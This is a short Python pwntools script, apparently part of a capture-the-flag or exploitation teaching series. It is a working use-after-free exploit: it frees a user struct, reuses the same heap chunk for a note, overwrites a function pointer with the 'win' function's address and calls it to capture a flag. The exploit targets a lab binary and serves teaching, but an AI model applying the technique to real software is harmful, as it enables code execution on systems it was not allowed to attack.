"""09 Use-after-free: free the user struct, allocate a note of the same size (it gets the same chunk),
write win's address where the function pointer was, then call greet through the dangling pointer."""
from common import start, step, show, done, find_flag, protections
from pwn import p64

elf, io = start("09")
show("protections", protections(elf))
show("win", hex(elf.symbols["win"]))
menu = lambda c: io.sendlineafter(b"> ", str(c).encode())
menu(1); io.sendlineafter(b"name: ", b"alice")
menu(4); show("greet before", io.recvline().strip())
step("Delete the user (pointer kept), then a 32-byte note reuses the same 0x30 chunk")
menu(2); io.recvline()
menu(3); io.sendafter(b"note: ", p64(elf.symbols["win"]) + b"\x00" * 24)
step("greet() now calls u->greet, which is the first 8 bytes of our note")
menu(4)
out = io.recvuntil(b"> ")
io.sendline(b"5")              # the "> " prompt was already read by recvuntil
show("output", out)
done(find_flag(out))
